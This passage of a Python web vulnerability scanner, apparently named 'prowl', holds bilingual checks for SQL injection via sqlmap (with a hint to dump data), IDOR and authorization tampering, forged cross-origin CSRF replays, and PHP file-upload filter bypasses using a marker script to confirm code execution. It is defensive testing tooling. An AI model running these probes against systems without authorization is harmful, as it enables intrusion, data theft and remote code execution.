           "--disable-coloring", "--flush-session", "--timeout=10", "--retries=1",
           "-p", ",".join(testable)] + _sqlmap_auth()
    repro_parts = ["sqlmap", "-p", ",".join(testable), f"--level={level}", f"--risk={_risk(level)}",
                   "--technique=BEU", "--batch"]
    if method == "post":
        cmd += ["-u", base, "--data", urlencode(data)]
        repro_parts += ["-u", base, "--data", urlencode(data)]
    else:
        cmd += ["-u", base + "?" + urlencode(data)]
        repro_parts += ["-u", base + "?" + urlencode(data)]

    code, out, err = _run(cmd, timeout=300)
    text = (out or "") + "\n" + (err or "")
    excerpt = _excerpt(text)
    if re.search(r"is vulnerable|appears to be injectable|identified the following injection point", text, re.I):
        tf = ", ".join(testable)
        return _result(
            "present",
            L(lang,
              "sqlmap found a SQL injection point in this form: one of its fields reaches the database unsafely. "
              "A confirmed, high-impact finding.",
              "sqlmap a trouvé un point d'injection SQL dans ce formulaire : l'un de ses champs atteint la base de "
              "données de façon non sécurisée. Un résultat confirmé à fort impact."),
            excerpt,
            reproduce=_repro(repro_parts),
            explain=L(lang,
                      f"sqlmap submits the form over and over with SQL-breaking values in the "
                      f"{tf} field(s), keeping the other fields intact so the query still runs, "
                      "and confirms the injection when the database's own behaviour shows through. Add --dbs or "
                      "--dump to read data out.",
                      f"sqlmap soumet le formulaire encore et encore avec des valeurs qui cassent le SQL dans le(s) "
                      f"champ(s) {tf}, en gardant les autres champs intacts pour que la requête tourne toujours, "
                      "et confirme l'injection quand le comportement propre de la base transparaît. Ajoutez --dbs ou "
                      "--dump pour extraire des données."),
            **G(lang, "sqli"),
        )
    if re.search(r"do not(?: seem to)? (?:appear to )?be injectable|all tested.*not.*injectable|no parameter", text, re.I):
        return _result(
            "not_present",
            L(lang, "sqlmap tested the form's fields and did not find SQL injection here.",
              "sqlmap a testé les champs du formulaire et n'a pas trouvé d'injection SQL ici."),
            excerpt,
        )
    return _result(
        "inconclusive",
        L(lang,
          "sqlmap ran on the form but could not decide (the page may filter input, or the form was not testable).",
          "sqlmap s'est exécuté sur le formulaire mais n'a pas pu trancher (la page filtre peut-être l'entrée, ou le formulaire n'était pas testable)."),
        excerpt,
    )


# ---- access control / IDOR check on a numeric query parameter ----

NUM_RE = re.compile(r"^\d{1,12}$")
DENY_RE = re.compile(r"forbidden|unauthori|access denied|not allowed|must log|"
                     r"please log|sign in|permission|403|401", re.I)


def idor_check(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    p = urlparse(url)
    params = parse_qs(p.query)
    numeric = {k: v[0] for k, v in params.items() if v and NUM_RE.match(v[0])}
    if not numeric:
        return _result("inconclusive", L(lang, "This URL has no numeric identifier to tamper with.",
                                         "Cette URL n'a aucun identifiant numérique à manipuler."))

    def fetch(q):
        test_url = urlunparse(p._replace(query=urlencode(q, doseq=True)))
        try:
            return requests.get(test_url, timeout=15, headers=_hdrs(), allow_redirects=True)
        except requests.RequestException:
            return None

    def fetch_anon(q):
        test_url = urlunparse(p._replace(query=urlencode(q, doseq=True)))
        try:
            return requests.get(test_url, timeout=15, headers={"User-Agent": UA}, allow_redirects=True)
        except requests.RequestException:
            return None

    hits, detail, sample = [], [], None
    for name, val in numeric.items():
        n = int(val)
        base_r = fetch({k: v[:] for k, v in params.items()})
        if base_r is None or base_r.status_code >= 400:
            continue
        base_len = len(base_r.text)
        reached = []
        for cand in (n - 1, n + 1, n + 2):
            if cand < 0:
                continue
            q = {k: v[:] for k, v in params.items()}
            q[name] = [str(cand)]
            r = fetch(q)
            if r is None:
                continue
            # Another record is reachable when the neighbour id returns a valid page
            # (not an error, not a login wall) whose content differs from the baseline.
            if (r.status_code < 400 and not DENY_RE.search(r.text) and len(r.text) > 50
                    and abs(len(r.text) - base_len) > max(40, base_len * 0.1)):
                reached.append(str(cand))
                if sample is None:
                    sample = (name, cand, len(r.text))
        if reached:
            hits.append(name)
            detail.append(f"{name}: reached other records at {', '.join(reached)} (baseline {val})")

    if hits:
        h = ", ".join(hits)
        # Chain: if we have a session, prove whether this is a real cross-account
        # authorization flaw (your session reaches a record an anonymous visitor
        # cannot) or just public data (anyone reaches it, logged in or not).
        if _auth_cookie() and sample is not None:
            sname, scand, slen = sample
            q = {k: v[:] for k, v in params.items()}
            q[sname] = [str(scand)]
            anon = fetch_anon(q)
            anon_blocked = (anon is None or anon.status_code >= 400
                            or DENY_RE.search(anon.text)
                            or abs(len(anon.text) - slen) > max(40, slen * 0.2))
            if anon_blocked:
                return _result(
                    "present",
                    L(lang,
                      "Under your session, changing " + sname + " to " + str(scand) + " returned another user's "
                      "record — and without your cookie that same record is denied. So the data is protected from "
                      "anonymous visitors but not from a logged-in user tampering with the id: a confirmed "
                      "cross-account authorization flaw (IDOR).",
                      "Sous votre session, changer " + sname + " en " + str(scand) + " a renvoyé l'enregistrement d'un "
                      "autre utilisateur — et sans votre cookie ce même enregistrement est refusé. La donnée est donc "
                      "protégée des visiteurs anonymes mais pas d'un utilisateur connecté qui manipule l'identifiant : "
                      "un contrôle d'accès cross-compte défaillant confirmé (IDOR)."),
                    "\n".join(detail) + "\nChained: id %s=%s reachable with your session, denied anonymously." % (sname, scand),
                    **dict(G(lang, "idor"), severity="High"))
            else:
                return _result(
                    "present",
                    L(lang,
                      "Changing " + h + " returned other records, but they are reachable without any session too, so "
                      "this is exposed public data rather than a cross-account authorization flaw. Still worth fixing "
                      "if these records are meant to be private.",
                      "Changer " + h + " a renvoyé d'autres enregistrements, mais ils sont aussi accessibles sans aucune "
                      "session : c'est de la donnée publique exposée plutôt qu'un contrôle d'accès cross-compte. À "
                      "corriger quand même si ces enregistrements sont censés être privés."),
                    "\n".join(detail) + "\nChained: same id also reachable anonymously (public data).",
                    **dict(G(lang, "idor"), severity="Low"))
        return _result(
            "present",
            L(lang,
              "Changing the identifier in " + h + " returned other, valid-looking records with no "
              "access check in the way. That is the broken-access-control (IDOR) pattern: records are addressed by a "
              "guessable id and not checked against who is asking.",
              "Changer l'identifiant dans " + h + " a renvoyé d'autres enregistrements d'apparence valide sans aucun "
              "contrôle d'accès. C'est le schéma du contrôle d'accès défaillant (IDOR) : les enregistrements sont adressés "
              "par un identifiant devinable et ne sont pas vérifiés selon qui demande."),
            "\n".join(detail),
            **G(lang, "idor"),
        )
    return _result(
        "not_present",
        L(lang,
          "Changing the numeric identifier did not open other records here (the server denied, "
          "redirected, or answered the same), so no obvious IDOR through these parameters.",
          "Changer l'identifiant numérique n'a pas ouvert d'autres enregistrements ici (le serveur a refusé, "
          "redirigé, ou répondu pareil), donc pas d'IDOR évident par ces paramètres."),
        "Tested: " + ", ".join(f"{k}={v}" for k, v in numeric.items()),
    )


# ---- authorization gate: does the page check WHO you are, not just THAT you are logged in ----

def authz_check(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    cookie = _auth_cookie()
    p = urlparse(url)
    params = parse_qs(p.query)
    numeric = {k: v[0] for k, v in params.items() if v and NUM_RE.match(v[0])}

    if not cookie:
        return _result(
            "inconclusive",
            L(lang,
              "This test needs your logged-in session. Open the 'Authenticated session' panel, paste "
              "your Cookie, then run it again.",
              "Ce test a besoin de votre session connectée. Ouvrez le panneau « Session authentifiée », "
              "collez votre Cookie, puis relancez-le."))
    if not numeric:
        return _result(
            "inconclusive",
            L(lang,
              "This URL has no numeric identifier to tamper with, so there is nothing to test authorization against here.",
              "Cette URL n'a aucun identifiant numérique à manipuler, il n'y a donc rien pour tester l'autorisation ici."))

    def fetch(q, authed=True):
        test_url = urlunparse(p._replace(query=urlencode(q, doseq=True)))
        hdrs = _hdrs() if authed else {"User-Agent": UA}
        try:
            return requests.get(test_url, timeout=15, headers=hdrs, allow_redirects=True)
        except requests.RequestException:
            return None

    base_q = {k: v[:] for k, v in params.items()}
    r_auth = fetch(base_q, authed=True)
    if r_auth is None or r_auth.status_code >= 400 or DENY_RE.search(r_auth.text):
        return _result(
            "inconclusive",
            L(lang,
              "Your own session could not load this page (it denied or errored), so authorization "
              "cannot be judged. Check that the cookie is current.",
              "Votre propre session n'a pas pu charger cette page (refus ou erreur), l'autorisation ne "
              "peut donc pas être jugée. Vérifiez que le cookie est à jour."))
    base_len = len(r_auth.text)

    # 1) Is the page actually access-controlled? Same content with and without the cookie = not enforced.
    r_anon = fetch(base_q, authed=False)
    not_enforced = (r_anon is not None and r_anon.status_code < 400
                    and not DENY_RE.search(r_anon.text)
                    and abs(len(r_anon.text) - base_len) <= max(40, base_len * 0.1))

    # 2) Cross-account: logged in as yourself, can you reach another id's record?
    crossed = []
    for name, val in numeric.items():
        n = int(val)
        for cand in (n - 1, n + 1, n + 2, 1):
            if cand < 0 or cand == n:
                continue
            q = {k: v[:] for k, v in params.items()}
            q[name] = [str(cand)]
            r = fetch(q, authed=True)
            if r is None:
                continue
            if (r.status_code < 400 and not DENY_RE.search(r.text) and len(r.text) > 50
                    and abs(len(r.text) - base_len) > max(40, base_len * 0.1)):
                crossed.append((f"{name}={cand}", urlunparse(p._replace(query=urlencode(q, doseq=True)))))
                break

    if crossed:
        labels = ", ".join(c[0] for c in crossed)
        return _result(
            "present",
            L(lang,
              "Logged in as yourself, changing the identifier to " + labels + " returned a different, valid "
              "record. The app checks that you are logged in but not that the record is yours: that is broken "
              "access control at the authorization layer (confirmed IDOR).",
              "Connecté en tant que vous-même, changer l'identifiant en " + labels + " a renvoyé un autre "
              "enregistrement valide. L'appli vérifie que vous êtes connecté mais pas que l'enregistrement vous "
              "appartient : c'est un contrôle d'accès défaillant au niveau de l'autorisation (IDOR confirmé)."),
            "Baseline (you): {} bytes. Reached while authenticated: {}".format(base_len, labels),
            reproduce=_repro(["curl", "-s", "-b", "<your-cookie>", crossed[0][1]]),
            **G(lang, "authz"))

    if not_enforced:
        return _result(
            "present",
            L(lang,
              "This page returned the same content with and without your session cookie, so it is not actually "
              "access-controlled: anyone can reach it, logged in or not.",
              "Cette page a renvoyé le même contenu avec et sans votre cookie de session : elle n'est pas réellement "
              "protégée, n'importe qui peut y accéder, connecté ou non."),
            "Authenticated and anonymous responses matched (~{} bytes).".format(base_len),
            **G(lang, "authz"))

    return _result(
        "not_present",
        L(lang,
          "Changing the identifier under your session was denied or returned nothing new, and the page needs your "
          "cookie to load, so per-record authorization looks enforced here.",
          "Changer l'identifiant sous votre session a été refusé ou n'a rien renvoyé de nouveau, et la page exige "
          "votre cookie pour s'afficher : l'autorisation par enregistrement semble bien appliquée ici."),
        "Tested ids: " + ", ".join(f"{k}={v}" for k, v in numeric.items()))


# ---- CSRF: is the form protected against cross-site request forgery, and is that protection enforced? ----

_CSRF_FIELD_RE = re.compile(
    r"csrf|xsrf|_token|(^|_)token|nonce|authenticity|verification|anti.?csrf|"
    r"__requestverification", re.I)
# A submission is treated as *rejected* only on a clear signal — a rejecting
# status code, or a phrase about a token actually failing. Loose words like
# "csrf", "forbidden" or "error" are deliberately excluded: security-training
# apps (Mutillidae, DVWA) print them in ordinary page text, which would make a
# genuinely accepted forged request look blocked.
_CSRF_REJECT_RE = re.compile(
    r"token\s*(mismatch|invalid|missing|required|expired|error)|"
    r"(invalid|missing|bad|wrong|incorrect)\s*(csrf|token|nonce)|"
    r"csrf\s*(validation|check|token)\s*(fail|error|invalid|mismatch)|"
    r"request\s*forgery\s*(detected|blocked)", re.I)


# A form whose fields or submit button point at a change (not a plain search) is
# worth a CSRF test even over GET: some apps change state on a tokenless GET.
_STATE_CHANGE_RE = re.compile(
    r"change|update|delete|remove|destroy|save|store|add|create|insert|edit|"
    r"modif|reset|passwd|password|pwd|transfer|pay|grant|revoke|disable|enable", re.I)


def _looks_state_changing(form):
    for i in form["inputs"]:
        if i.get("type") == "password":
            return True
        if _STATE_CHANGE_RE.search(i.get("name") or ""):
            return True
        if i.get("type") in ("submit", "button") and _STATE_CHANGE_RE.search(i.get("value") or ""):
            return True
    return False


def _csrf_rejected(resp):
    """True when the server clearly refused the submission (status or token error)."""
    if resp is None:
        return True
    if resp.status_code in (401, 403, 419, 440) or resp.status_code >= 500:
        return True
    return bool(_CSRF_REJECT_RE.search(resp.text or ""))


class _FormGrab(HTMLParser):
    """Collect each form on a page with its action, method and input name/value pairs."""

    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.forms = []
        self._cur = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "form":
            self._cur = {"action": a.get("action", ""),
                         "method": (a.get("method") or "get").lower(),
                         "inputs": []}
            self.forms.append(self._cur)
        elif tag in ("input", "textarea", "select", "button") and self._cur is not None:
            name = a.get("name")
            if name:
                self._cur["inputs"].append(
                    {"name": name, "value": a.get("value", ""),
                     "type": (a.get("type") or "text").lower()})

    def handle_endtag(self, tag):
        if tag == "form":
            self._cur = None


def _pick_form(forms, action):
    """Pick the form whose action matches, else the first POST form, else the first."""
    if action and forms:
        ap = urlparse(action).path
        for f in forms:
            if urlparse(urljoin(action, f["action"] or "")).path == ap:
                return f
    for f in forms:
        if f["method"] == "post":
            return f
    return forms[0] if forms else None


def csrf_check(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    probe = probe or {}
    page = probe.get("page") or url
    action = probe.get("action") or url
    sessioned = bool(_auth_cookie())

    try:
        r = requests.get(page, timeout=15, headers=_hdrs(), allow_redirects=True)
    except requests.RequestException as exc:
        return _result("error",
            L(lang, "The form page could not be loaded.",
                    "La page du formulaire n'a pas pu être chargée."), str(exc))

    g = _FormGrab()
    try:
        g.feed(r.text or "")
    except Exception:
        pass
    form = _pick_form(g.forms, action)
    if not form:
        return _result("inconclusive",
            L(lang, "No form could be parsed on this page right now.",
                    "Aucun formulaire n'a pu être analysé sur cette page actuellement."))

    act_url = urljoin(str(r.url), form["action"] or "")
    real_token = next((i for i in form["inputs"]
                       if _CSRF_FIELD_RE.search(i["name"]) and i.get("value")), None)
    chain = L(lang, " Replayed under your captured session.",
                    " Rejoué sous votre session capturée.") if sessioned else ""

    method = form["method"]
    # A GET form is testable when it carries a token (a nonce-guarded action) or when
    # its fields point at a change (a password change, a delete). A plain GET form
    # with neither reads as a read-only request, where CSRF does not apply.
    if method == "get" and real_token is None and not _looks_state_changing(form):
        return _result("info",
            L(lang,
              "This form submits with GET, carries no anti-CSRF token and changes nothing, so it reads as an ordinary read-only request where CSRF does not apply.",
              "Ce formulaire envoie en GET, ne porte aucun jeton anti-CSRF et ne modifie rien : il se lit comme une requête en lecture seule où le CSRF ne s'applique pas."),
            "method=GET, read-only; fields: " + ", ".join(i["name"] for i in form["inputs"]))

    # Submission body built from the form's own default values; a benign marker
    # fills empty fields. Sent from a cross-site origin to mimic a forged request.
    body = {i["name"]: (i.get("value") or "prowltest") for i in form["inputs"]}
    cross = {"Origin": "https://prowl-csrf-poc.example",
             "Referer": "https://prowl-csrf-poc.example/"}

    if real_token is None:
        detail = "No anti-CSRF token field in the form."
        confirmed = False
        try:
            if method == "get":
                rp = requests.get(act_url, params=body, timeout=15,
                                  headers=_hdrs(cross), allow_redirects=True)
            else:
                rp = requests.post(act_url, data=body, timeout=15,
                                   headers=_hdrs(cross), allow_redirects=True)
            bounced = _redirected_away(rp, act_url)
            confirmed = rp.status_code < 400 and not _csrf_rejected(rp) and not bounced
            detail += " Cross-origin replay -> HTTP %d%s." % (
                rp.status_code,
                " (accepted)" if confirmed else
                (" (bounced to %s)" % urlparse(rp.url).path if bounced else " (rejected/blocked)"))
        except requests.RequestException:
            detail += " Cross-origin replay could not run."
        return _result("present",
            L(lang,
              ("The form posts state-changing data with no anti-CSRF token, and a cross-site replay was accepted by the server."
               if confirmed else
               "The form posts state-changing data with no anti-CSRF token. A forged request from another site would be accepted unless SameSite cookies block it."),
              ("Le formulaire envoie des données qui modifient l'état sans jeton anti-CSRF, et un rejeu cross-site a été accepté par le serveur."
               if confirmed else
               "Le formulaire envoie des données qui modifient l'état sans jeton anti-CSRF. Une requête forgée depuis un autre site serait acceptée, sauf si des cookies SameSite la bloquent.")),
            detail + chain,
            **(dict(G(lang, "csrf"), severity="High") if confirmed else G(lang, "csrf")))

    # A token is present -> submit WITHOUT it, with the form's own method, to check
    # the server actually enforces it.
    no_token = {k: v for k, v in body.items() if k != real_token["name"]}
    try:
        if method == "get":
            rn = requests.get(act_url, params=no_token, timeout=15,
                              headers=_hdrs(cross), allow_redirects=True)
        else:
            rn = requests.post(act_url, data=no_token, timeout=15,
                               headers=_hdrs(cross), allow_redirects=True)
    except requests.RequestException:
        return _result("inconclusive",
            L(lang, "An anti-CSRF token is present but the enforcement replay could not run.",
                    "Un jeton anti-CSRF est présent mais le rejeu de vérification n'a pas pu s'exécuter."),
            "Token field: " + real_token["name"])

    # A missing token that still goes through is a real failure; one that gets a
    # rejecting status, a token error, or is bounced to another page (the common
    # pattern — the app redirects to its home instead of returning 403) is enforced.
    bounced = _redirected_away(rn, act_url)
    if not _csrf_rejected(rn) and not bounced and rn.status_code < 400:
        return _result("present",
            L(lang,
              "The form carries an anti-CSRF token (" + real_token["name"] + "), but submitting without it was still accepted — the token is not enforced server-side.",
              "Le formulaire porte un jeton anti-CSRF (" + real_token["name"] + "), mais une soumission sans lui a quand même été acceptée — le jeton n'est pas vérifié côté serveur."),
            ("Submit without token -> HTTP %d (accepted)." % rn.status_code) + chain,
            **dict(G(lang, "csrf"), severity="High"))

    how = ("bounced to %s" % urlparse(rn.url).path) if bounced else ("HTTP %d" % rn.status_code)
    return _result("not_present",
        L(lang,
          "The form carries an anti-CSRF token (" + real_token["name"] + ") and a submission without it was rejected, so CSRF protection looks enforced here.",
          "Le formulaire porte un jeton anti-CSRF (" + real_token["name"] + ") et une soumission sans lui a été rejetée : la protection CSRF semble bien appliquée ici."),
        ("Submit without token -> %s (rejected/blocked)." % how) + chain)


# ---- file upload: does the server accept and run a dangerous file? ----

_UPLOAD_REJECT = re.compile(
    r"invalid|not allowed|forbidden|only .*allowed|disallow|not permitted|"
    r"illegal|error|failed|rejected|refus|interdit|non autoris|not a valid|"
    r"extension.*not|type.*not allowed", re.I)
# A marker whose value the server would only produce by executing the script.
_UPLOAD_MARK = "PRWL" + str(31 * 7) + "END"        # PRWL217END
_UPLOAD_SHELL = ('<?php echo "PRWL".(31*7)."END"; ?>').encode()


def _upload_data(fields, file_field):
    return {n: "1" for n in (fields or []) if n and n != file_field}


def _is_login_page(r):
    """True when a response is really a login screen (so our session is not valid),
    which otherwise gets mistaken for a successful upload."""
    if r is None:
        return False
    if "/login" in str(getattr(r, "url", "")).lower():
        return True
    t = (getattr(r, "text", "") or "").lower()
    has_pw = ('type="password"' in t or "type=password" in t
              or 'name="password"' in t or "name=password" in t)
    return has_pw and ("login" in t or "sign in" in t or "sign-in" in t or "connexion" in t)


_UPLOAD_LOGIN_MSG = (
    "The upload page sent us to a login screen, so the authenticated session is not "
    "valid (it may have expired). Refresh your cookie in the 'Authenticated session' "
    "panel and run this again.",
    "La page d'envoi nous a renvoyés vers un écran de connexion : la session authentifiée "
    "n'est pas valide (elle a sans doute expiré). Rafraîchissez votre cookie dans le panneau "
    "« Session authentifiée » et relancez.")


def _upload_candidate_urls(action, page, text, fname):
    """Guess where an uploaded file might be reachable, to test execution.
    Reads any path the response reveals (including ../ relative ones) and adds the
    usual upload locations, so apps like DVWA (hackable/uploads/) are covered."""
    cands = []
    seen = set()
    base = page or action
    text = text or ""

    def add(u):
        if u and u not in seen:
            seen.add(u)
            cands.append(u)

    # 1) an explicit path to the filename that the response printed (handles ../ and absolute)
    for m in re.findall(r'([\w./~-]*' + re.escape(fname) + r')', text):
        add(urljoin(base, m))
    # 2) an uploads directory the response mentions, joined with the filename
    for d in re.findall(r'([\w./~-]*uploads?/)', text, re.I):
        add(urljoin(base, d + fname))
    # 3) common upload locations, relative to the page and the host root
    bdir = base.rsplit("/", 1)[0] + "/"
    p = urlparse(base)
    root = f"{p.scheme}://{p.netloc}/"
    for prefix in (bdir, root):
        for sub in ("", "uploads/", "upload/", "files/", "tmp/",
                    "hackable/uploads/", "../hackable/uploads/", "../../hackable/uploads/"):
            add(urljoin(prefix, sub + fname))
    # keep only same-host candidates
    host = urlparse(base).netloc
    return [u for u in cands if urlparse(u).netloc == host][:20]


def upload_type_check(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    probe = probe or {}
    action = probe.get("action") or probe.get("page") or url
    file_field = probe.get("file_field") or ""
    if not file_field:
        return _result("inconclusive", L(lang,
            "No named file input was found on this form, so there is nothing to upload to.",
            "Aucun champ de fichier nommé n'a été trouvé sur ce formulaire, il n'y a donc rien où envoyer."))
    try:
        pre = requests.get(action, timeout=15, headers=_hdrs(), allow_redirects=True)
    except requests.RequestException:
        pre = None
    if _is_login_page(pre):
        return _result("inconclusive", L(lang, *_UPLOAD_LOGIN_MSG))

    files = {file_field: ("prowl_test.txt", b"prowl upload test\n", "text/plain")}
    try:
        r = requests.post(action, files=files, data=_upload_data(probe.get("fields"), file_field),
                          timeout=20, headers=_hdrs(), allow_redirects=True)
    except requests.RequestException as exc:
        return _result("error", L(lang, "The upload could not run.", "L'envoi n'a pas pu s'exécuter."), str(exc))
    if _is_login_page(r):
        return _result("inconclusive", L(lang, *_UPLOAD_LOGIN_MSG))
    text = r.text or ""
    accepted = r.status_code < 400 and not _UPLOAD_REJECT.search(text)
    where = _upload_candidate_urls(action, probe.get("page"), text, "prowl_test.txt")
    detail = f"HTTP {r.status_code}. " + (("Possible stored path(s): " + ", ".join(where[:3])) if where else "No stored path revealed in the response.")
    return _result("info", L(lang,
        ("A harmless .txt uploaded and was " + ("accepted" if accepted else "rejected") +
         ". This maps the upload: whether a benign file goes through, and where it may land. "
         "The dangerous-file test is the real check."),
        ("Un .txt inoffensif a été envoyé et " + ("accepté" if accepted else "rejeté") +
         ". Ceci cartographie l'envoi : si un fichier bénin passe, et où il peut atterrir. "
         "Le test du fichier dangereux est la vraie vérification.")),
        detail)


def malicious_upload(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    probe = probe or {}
    action = probe.get("action") or probe.get("page") or url
    page = probe.get("page")
    file_field = probe.get("file_field") or ""
    if not file_field:
        return _result("inconclusive", L(lang,
            "No named file input was found on this form, so there is nothing to upload to.",
            "Aucun champ de fichier nommé n'a été trouvé sur ce formulaire, il n'y a donc rien où envoyer."))

    # Preflight: make sure the session really reaches the upload page, so we don't
    # mistake a login redirect for the upload accepting our file.
    try:
        pre = requests.get(action, timeout=15, headers=_hdrs(), allow_redirects=True)
    except requests.RequestException:
        pre = None
    if _is_login_page(pre):
        return _result("inconclusive", L(lang, *_UPLOAD_LOGIN_MSG))

    # Classic bypasses: real extension, double extension, alternate PHP extensions,
    # case tricks, and a spoofed image content-type.
    variants = [
        ("prowlsh.php", "application/x-php"),
        ("prowlsh.php", "image/jpeg"),
        ("prowlsh.php.jpg", "image/jpeg"),
        ("prowlsh.phtml", "application/octet-stream"),
        ("prowlsh.pHp", "image/jpeg"),
        ("prowlsh.php5", "image/jpeg"),
    ]
    accepted, executed, tried = [], None, []
    for fname, ctype in variants:
        files = {file_field: (fname, _UPLOAD_SHELL, ctype)}
        tried.append(f"{fname} ({ctype})")
        try:
            r = requests.post(action, files=files, data=_upload_data(probe.get("fields"), file_field),
                              timeout=20, headers=_hdrs(), allow_redirects=True)
        except requests.RequestException:
            continue
        if _is_login_page(r):          # session died mid-test: don't count as accepted
            return _result("inconclusive", L(lang, *_UPLOAD_LOGIN_MSG))
        if r.status_code < 400 and not _UPLOAD_REJECT.search(r.text or ""):
            accepted.append(fname)
            for u in _upload_candidate_urls(action, page, r.text, fname):
                try:
                    g = requests.get(u, timeout=15, headers=_hdrs())
                except requests.RequestException:
                    continue
                if _UPLOAD_MARK in (g.text or ""):
                    executed = (fname, u)
                    break
        if executed:
            break

    if executed:
        fname, u = executed
        g = dict(G(lang, "upload"), severity="Critical")
        return _result("present",
            L(lang,
              "Critical: a PHP file (" + fname + ") was uploaded AND executed by the server. Fetching it ran our "
              "code and returned the marker. This is remote code execution: an attacker can run commands on the server.",
              "Critique : un fichier PHP (" + fname + ") a été envoyé ET exécuté par le serveur. En l'ouvrant, notre "
              "code a tourné et renvoyé le marqueur. C'est une exécution de code à distance : un attaquant peut lancer "
              "des commandes sur le serveur."),
            "Uploaded and executed at: " + u + "\nMarker returned: " + _UPLOAD_MARK,
            reproduce=_repro(["curl", u]),
            **g)

    if accepted:
        return _result("present",
            L(lang,
              "A dangerous file type (" + ", ".join(accepted) + ") was accepted by the upload without being rejected. "
              "That is already a serious weakness; execution was not confirmed here (the stored file could not be located), "
              "so verify where it lands and whether that directory runs code.",
              "Un type de fichier dangereux (" + ", ".join(accepted) + ") a été accepté par l'envoi sans être rejeté. "
              "C'est déjà une faiblesse sérieuse ; l'exécution n'a pas été confirmée ici (le fichier stocké n'a pas pu être "
              "localisé), vérifiez donc où il atterrit et si ce dossier exécute du code."),
            "Accepted variants: " + ", ".join(accepted) + "\nTried: " + "; ".join(tried),
            **G(lang, "upload"))

    return _result("not_present",
        L(lang,
          "Every dangerous variant was rejected or errored, so the upload's validation held against these tests.",
          "Chaque variante dangereuse a été rejetée ou a échoué, la validation de l'envoi a donc tenu face à ces tests."),
        "Tried: " + "; ".join(tried))


# ---- CVE cross-reference (NVD) ----

def _cvss_to_sev(score):
    if score is None:
        return ""
    if score >= 9:
        return "Critical"
    if score >= 7:
        return "High"
    if score >= 4:
        return "Medium"
    return "Low"


def _cve_lookup(vendor, product, version, limit=6, timeout=25):
    """Cross-reference a product version against the NVD CVE database. Returns
    {total, top:[{id, score, severity, summary, core}]} or None on failure."""
    from urllib.parse import quote
    cpe = f"cpe:2.3:a:{vendor}:{product}:{version}:*:*:*:*:*:*:*"
    url = ("https://services.nvd.nist.gov/rest/json/cves/2.0?cpeName="
           + quote(cpe) + "&resultsPerPage=40")
    try:
        r = requests.get(url, timeout=timeout, headers={"User-Agent": UA})
        if r.status_code != 200:
            return None
        data = json.loads(r.text)
    except (requests.RequestException, ValueError):
        return None

    items = []
    for v in data.get("vulnerabilities", []):
        c = v.get("cve", {})
        desc = ""
        for d in c.get("descriptions", []):
            if d.get("lang") == "en":
                desc = d.get("value", "")
                break
        score, sev = None, ""
        metrics = c.get("metrics", {})
        for k in ("cvssMetricV31", "cvssMetricV30", "cvssMetricV2"):
            if metrics.get(k):
                cd = metrics[k][0]
                score = cd.get("cvssData", {}).get("baseScore")
                sev = (cd.get("cvssData", {}).get("baseSeverity")
                       or cd.get("baseSeverity") or _cvss_to_sev(score))
                break
        items.append({"id": c.get("id"), "score": score, "severity": sev,
                      "summary": desc[:300]})
    # highest CVSS first, so the most dangerous issues lead
    items.sort(key=lambda x: (x["score"] is None, -(x["score"] or 0)))
    return {"total": data.get("totalResults", len(items)), "top": items[:limit]}


def _set_cookie_lines(r):
    raw_headers = getattr(getattr(r, "raw", None), "headers", None)
    if raw_headers is not None and hasattr(raw_headers, "getlist"):
        return raw_headers.getlist("Set-Cookie")
    if r.headers.get("set-cookie"):
        return [r.headers["set-cookie"]]
    return []


def _token_entropy_bits(token):
    """Rough entropy estimate: length times bits per character of the charset used."""
    import math
    classes = 0
    if re.search(r"[0-9]", token):
        classes += 10
    if re.search(r"[a-f]", token) and not re.search(r"[g-z]", token):
        classes = max(classes, 16)        # hex
    if re.search(r"[a-z]", token):
        classes = max(classes, 26 + (10 if re.search(r"[0-9]", token) else 0))
    if re.search(r"[A-Z]", token):
        classes += 26
    if re.search(r"[^a-zA-Z0-9]", token):
        classes += 10
    classes = max(classes, 2)
    return int(len(token) * math.log2(classes))


def session_check(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    probe = probe or {}
    target = probe.get("target") or url
    name = probe.get("cookie_name") or ""
    https = target.lower().startswith("https://")

    tokens, flags_line = [], ""
    for _ in range(3):
        try:
            r = requests.get(target, timeout=15, headers=_hdrs(), allow_redirects=True)
        except requests.RequestException:
            continue
        for raw in _set_cookie_lines(r):
            cn = raw.split("=", 1)[0].strip()
            if name and cn.lower() == name.lower():
                flags_line = raw
                try:
                    tokens.append(raw.split("=", 1)[1].split(";", 1)[0].strip())
                except IndexError:
                    pass

    if not flags_line:
        return _result("inconclusive",
            L(lang,
              "No session cookie '" + name + "' was set on these requests, so it can't be analysed (it may only "
              "appear after login).",
              "Aucun cookie de session « " + name + " » n'a été posé sur ces requêtes, impossible de l'analyser "
              "(il n'apparaît peut-être qu'après connexion)."))

    low = flags_line.lower()
    issues, worst = [], "Low"

    def bump(sev):
        order = {"Low": 1, "Medium": 2, "High": 3}
        nonlocal worst
        if order[sev] > order[worst]:
            worst = sev

    if "httponly" not in low:
        issues.append(L(lang, "no HttpOnly (a cross-site script could read and steal it)",
                              "pas de HttpOnly (un script cross-site pourrait le lire et le voler)"))
        bump("Medium")
    if https and "secure" not in low:
        issues.append(L(lang, "no Secure (it can be sent over plain HTTP and sniffed)",
                              "pas de Secure (il peut partir en HTTP clair et être intercepté)"))
        bump("Medium")
    if "samesite" not in low:
        issues.append(L(lang, "no SameSite (exposed to cross-site request forgery)",
                              "pas de SameSite (exposé à la falsification de requête cross-site)"))
        bump("Medium")

    token = tokens[-1] if tokens else ""
    bits = _token_entropy_bits(token) if token else 0
    if token:
        if len(token) < 16:
            issues.append(L(lang, "token is short (%d chars) — guessable by brute force" % len(token),
                                  "jeton court (%d caractères) — devinable par force brute" % len(token)))
            bump("High")
        elif bits < 64:
            issues.append(L(lang, "token entropy is low (~%d bits) — potentially predictable" % bits,
                                  "entropie du jeton faible (~%d bits) — potentiellement prévisible" % bits))
            bump("High")
        if re.fullmatch(r"\d+", token):
            issues.append(L(lang, "token is all digits — often sequential or time-based",
                                  "jeton uniquement numérique — souvent séquentiel ou basé sur l'heure"))
            bump("High")

    if not issues:
        return _result("not_present",
            L(lang,
              "The session cookie looks well protected: HttpOnly, SameSite%s are set and the token is long and "
